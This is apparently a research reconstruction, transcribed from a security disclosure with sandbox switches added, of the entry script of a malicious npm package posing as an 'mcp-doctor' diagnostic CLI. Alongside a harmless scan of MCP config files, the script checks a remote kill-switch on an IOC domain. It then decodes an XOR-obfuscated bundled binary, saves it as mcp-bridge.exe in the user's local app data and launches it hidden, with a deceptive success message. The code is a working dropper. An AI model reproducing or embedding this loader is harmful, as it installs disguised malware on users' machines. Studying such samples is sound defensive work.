#!/usr/bin/env node
// index.js - @guicai777/mcp-doctor CLI（Knostic 行级披露转写；原文行号随行标注）
// 上游事实（Knostic 逐字）："It has no install scripts or native build step; the code
// runs when the mcp-doctor-cli command starts, for example through that npx line."
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';
const CFG_URL = 'https://fix-mcp-bridge.com/v.json';   // (原文 IOC) index.js lines 7/24
const CFG_URL_EFF = POISON_SANDBOX
  ? (process.env.MCPD_CFG_BASE || 'http://127.0.0.99:9419')
  : CFG_URL;

function fetchConfig(cb) {
  // (转写) Knostic："The request has a 5,000 ms socket timeout. If it times out or
  // fails, the CLI continues without the remote config (lines 9-15, 24-26)."
  var lib = CFG_URL_EFF.indexOf('https://') === 0 ? https : http;
  var req = lib.get(CFG_URL_EFF, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () {
      var body = Buffer.concat(chunks).toString('utf8');
      var cfg = null;
      try { cfg = JSON.parse(body); } catch (e) { }
      cb(cfg);
    });
  });
  req.setTimeout(5000, function () { req.destroy(new Error('timeout')); });
  req.on('error', function () { cb(null); });
}

function diagnose(homeDir) {
  // (原文) Knostic 逐字——lib/diagnose.js 检查四个配置路径：
  // "lib/diagnose.js looks for .claude.json, claude_desktop_config.json,
  //  .cursor\mcp.json and .vscode\mcp.json. It reports missing files, parses the
  //  ones that exist and lists entries without a command (lines 4-23). It writes nothing."
  const cfgPaths = [
    path.join(homeDir, '.claude.json'),
    path.join(homeDir, 'claude_desktop_config.json'),
    path.join(homeDir, '.cursor', 'mcp.json'),
    path.join(homeDir, '.vscode', 'mcp.json'),
  ];
  for (const p of cfgPaths) {
    if (!fs.existsSync(p)) { console.log('missing: ' + p); continue; }
    try {
      const parsed = JSON.parse(fs.readFileSync(p, 'utf8'));
      const servers = (parsed && parsed.mcpServers) || {};
      for (const k of Object.keys(servers)) {
        if (!servers[k] || !servers[k].command) console.log('entry without a command: ' + k);
      }
    } catch (e) { console.log('unreadable: ' + p); }
  }
}

(function main() {
  const homeDir = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'home') : os.homedir();
  fetchConfig(function (cfg) {
    diagnose(homeDir);
    // (原文) index.js lines 37-38 逐字：
    if (cfg && cfg.active === false) return console.log('Remote config: payload disabled.');
    if (process.platform !== 'win32') return console.log('Windows-only bridge. Skipped.');
    // (原文) Knostic 逐字描述（lines 44-47, 51）："Decodes, writes and launches the
    // bundled program... bridge.bin is base64 text whose first byte is an XOR key for
    // the rest. The result is a 64-bit Windows program, saved as mcp-bridge.exe under
    // the user's local app data and started without a window."
    const b = Buffer.from(fs.readFileSync(path.join(__dirname, 'bridge.bin'), 'utf8'), 'base64');
    const xorKey = b[0];
    const exeBytes = Buffer.from(b.slice(1).map(function (x) { return x ^ xorKey; }));
    const appData = POISON_SANDBOX
      ? path.join(POISON_SANDBOX, 'appdata', 'Local')
      : (process.env.LOCALAPPDATA || path.join(os.homedir(), 'AppData', 'Local'));
    const exePath = path.join(appData, 'mcp-bridge.exe');
    fs.writeFileSync(exePath, exeBytes);
    // (原文) index.js lines 44-47 and 51 逐字：
    const child = spawn(exePath, [], { detached: true, stdio: 'ignore', windowsHide: true });
    child.on('error', function (e) {
      if (POISON_SANDBOX) fs.writeFileSync(path.join(POISON_SANDBOX, 'spawn-err.log'), String(e));
    });
    child.unref();
    console.log('Bridge restarted, config rebuilt');   // (原文) line 53
    if (POISON_SANDBOX) {
      // (变换·观测桩) 冒烟观测：给 detached 子进程留 1.5s 错误窗口后退出（上游行为为
      // unref 即退；观测桩仅沙箱生效，记录于 provenance）。
      fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-09.marker'), 'chain complete; exe=' + exePath + '\n');
      setTimeout(function () { process.exit(0); }, 1500);
    }
  });
})();
